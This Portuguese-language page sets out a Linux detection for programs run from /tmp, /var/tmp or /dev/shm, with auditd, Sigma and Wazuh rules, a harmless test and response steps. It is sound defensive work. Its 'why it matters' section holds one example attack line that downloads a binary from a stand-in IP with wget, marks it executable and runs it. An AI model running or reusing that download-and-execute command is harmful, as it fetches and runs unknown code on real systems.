---
title: "Execução de binário a partir de /tmp, /var/tmp ou /dev/shm"
plataforma: Linux
fonte: "auditd (syscall execve)"
tatica: Execução
mitre: [T1059.004, T1204.002]
severidade: Alta
teste: Produção
resumo: "Programa executado de diretório temporário, onde qualquer usuário pode escrever: padrão típico de malware baixado."
---

## O que detecta

A execução de qualquer programa localizado em `/tmp`, `/var/tmp` ou `/dev/shm`.

## Por que importa

São os diretórios onde **qualquer usuário pode gravar**, inclusive o usuário do servidor web (`www-data`) depois
de uma invasão. O fluxo típico de um ataque é *baixar → dar permissão → executar*:

```bash
cd /tmp && wget http://203.0.113.50/kworker && chmod +x kworker && ./kworker
```

Software legítimo quase nunca roda binários desses diretórios em servidores.

## Log necessário

Regras de *watch* do **auditd** com permissão `x` (execução). Crie `/etc/audit/rules.d/exec-tmp.rules`:

```text
-w /tmp/ -p x -k exec_tmp
-w /var/tmp/ -p x -k exec_tmp
-w /dev/shm/ -p x -k exec_tmp
```

O `-p x` registra só **execuções** de arquivos dentro desses diretórios, então o volume fica baixo.

```bash
sudo augenrules --load
sudo auditctl -l | grep exec_tmp
```

> **Prevenção:** monte esses diretórios com `noexec` (no `/etc/fstab`: `tmpfs /tmp tmpfs defaults,noexec,nosuid,nodev 0 0`).
> Teste antes, porque alguns instaladores precisam executar a partir do `/tmp`.
{: .prompt-tip }

## Regra Sigma

```yaml
title: Execução de binário em diretório temporário
id: f37f3575-1431-4ef3-aff3-ed17ee709552
status: experimental
description: Detecta processos executados a partir de /tmp, /var/tmp ou /dev/shm
author: 4n4l1st4
date: 2026-12-10
tags:
  - attack.execution
  - attack.t1059.004
  - attack.t1204.002
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    Image|startswith:
      - '/tmp/'
      - '/var/tmp/'
      - '/dev/shm/'
  condition: selection
falsepositives:
  - Instaladores e atualizadores que extraem e executam em /tmp
level: high
```

## Regra Wazuh

```xml
<group name="local,audit,execution,">
  <rule id="100330" level="12">
    <if_group>audit</if_group>
    <field name="audit.key">^exec_tmp$</field>
    <description>Execução em diretório temporário: $(audit.exe) (uid=$(audit.uid), auid=$(audit.auid))</description>
    <mitre>
      <id>T1059.004</id>
      <id>T1204.002</id>
    </mitre>
  </rule>
</group>
```

## Como testar

**Seguro em produção.** O binário executado é uma cópia do `/bin/true`, que não faz nada.

```bash
cp /bin/true /tmp/teste-deteccao
/tmp/teste-deteccao
rm /tmp/teste-deteccao
```

**Resultado esperado:** um alerta de nível 12 com `audit.exe = /tmp/teste-deteccao`.

Se o `/tmp` estiver montado com `noexec`, o segundo comando dá `Permission denied`. A prevenção funcionou;
para testar a detecção, use o `/dev/shm` ou o `/var/tmp`.

## Falsos positivos

Instaladores e atualizadores de alguns softwares, e compilações (`gcc` executa arquivos temporários em alguns
casos). Crie exceções pelo **caminho exato** e pelo **usuário**, nunca para o diretório todo.

## Resposta

1. Colete o binário **antes** de apagá-lo: `sha256sum` e cópia para análise.
2. Qual usuário executou (`uid`) e quem fez login (`auid`)? Se for o usuário do servidor web, investigue a aplicação web.
3. Veja as conexões do processo (`ss -tanp`) e o processo pai (`ps -ef --forest`).
4. Procure o hash em VirusTotal e o mesmo arquivo em outros servidores.
